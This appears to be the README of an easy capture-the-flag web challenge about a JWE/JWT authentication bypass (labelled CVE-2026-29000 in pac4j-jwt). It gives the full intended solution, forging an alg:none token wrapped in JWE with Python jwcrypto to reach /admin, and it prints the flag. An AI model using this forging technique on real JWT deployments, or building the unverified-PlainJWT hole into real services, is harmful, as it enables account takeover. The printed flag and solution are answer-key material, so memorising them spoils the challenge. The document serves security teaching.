# 🧛 Nobility Archives — CTF Challenge

**Category:** Web Exploitation  
**Difficulty:** Easy  
**CVE:** CVE-2026-29000  
**Flag:** `AISEC{V4mp1r3_Hunt3r_D:Bl00dl4sT_0f_Th3_N0b1l1ty}`

---

## Setup & Run
```bash
docker build -t nobility-archives .
docker run -p 8080:8080 nobility-archives
```

### Prerequisites
- Java 17+
- Maven 3.8+

### Start the server
```bash
mvn spring-boot:run
```
Server starts at → **http://localhost:8080**

---

## Challenge Summary

The Nobility Archives is a restricted wiki secured by JWT authentication using the `pac4j-jwt` framework. Players must exploit an authentication bypass to reach the `/admin` panel and retrieve the flag.

### Vulnerability — CVE-2026-29000

When a **JWE** (encrypted JWT) token is received, the server:
1. Decrypts the outer JWE envelope ✅
2. Extracts the inner JWT payload
3. Checks if it's a `SignedJWT` → verifies signature ✅
4. ⚠️ If it's a `PlainJWT` (`alg: none`) → **skips verification entirely**
5. Claims are trusted blindly → **full authentication bypass**

---

## Intended Solution

### Manual Exploit Steps

**1. Get the public key**
```
GET /api/public-key
```

**2. Create a PlainJWT**
```
Header:  {"alg":"none"}
Payload: {"sub":"D","role":"nobility_admin","iss":"nobility-archives"}
Token:   base64url(header).base64url(payload).
```

**3. Encrypt as JWE**
```python
from jwcrypto import jwk, jwe
import json

key = jwk.JWK(**public_key_jwk)
token = jwe.JWE(
    plaintext=plain_jwt.encode(),
    protected=json.dumps({"alg":"RSA-OAEP-256","enc":"A256GCM","cty":"JWT"})
)
token.add_recipient(key)
forged = token.serialize(compact=True)
```

**4. Send forged token**
```
GET /admin
Authorization: Bearer <forged_jwe_token>
```

---

## Application Routes

| Route | Access | Notes |
|---|---|---|
| `/` | Public | Home / wiki |
| `/login` | Public | Issues JWE token |
| `/lore/hunters` | Public | Hints about D and alg:none |
| `/lore/nobility` | Public | Hints about public key |
| `/api/public-key` | Public | **Exposes RSA public key** |
| `/profile` | Authenticated | Shows current JWT |
| `/archives` | Hunter+ | More explicit hints |
| `/admin` | Nobility Admin | 🚩 FLAG location |

## Test Credentials

| Username | Password | Role |
|---|---|---|
| `guest` | `letmein` | visitor |

No credential exists for `nobility_admin` — it must be obtained via token forging.

---

## Project Structure

```
src/main/java/ctf/nobility/
├── NobilityArchivesApplication.java
├── config/
│   ├── RsaKeyConfig.java          ← RSA key pair generation
│   └── SecurityConfig.java        ← Spring Security (stateless JWT)
├── model/
│   ├── NobilityUser.java
│   └── LoginRequest.java
├── service/
│   ├── VulnerableJwtService.java  ← ⚠️ CVE-2026-29000 HERE
│   └── UserStoreService.java
├── security/
│   └── JwtAuthenticationFilter.java
└── controller/
    ├── AuthController.java        ← /api/login, /api/public-key
    └── WikiController.java        ← All HTML pages
```

## Key Lesson

> **Encryption ≠ Integrity.**  
> A JWE token proves the content was encrypted for the server. It does **not** prove who created it.  
> Without signature verification, any attacker with the public key can forge arbitrary identities.

---

*Inspired by Vampire Hunter D.*
*Built by J0eHarr7*
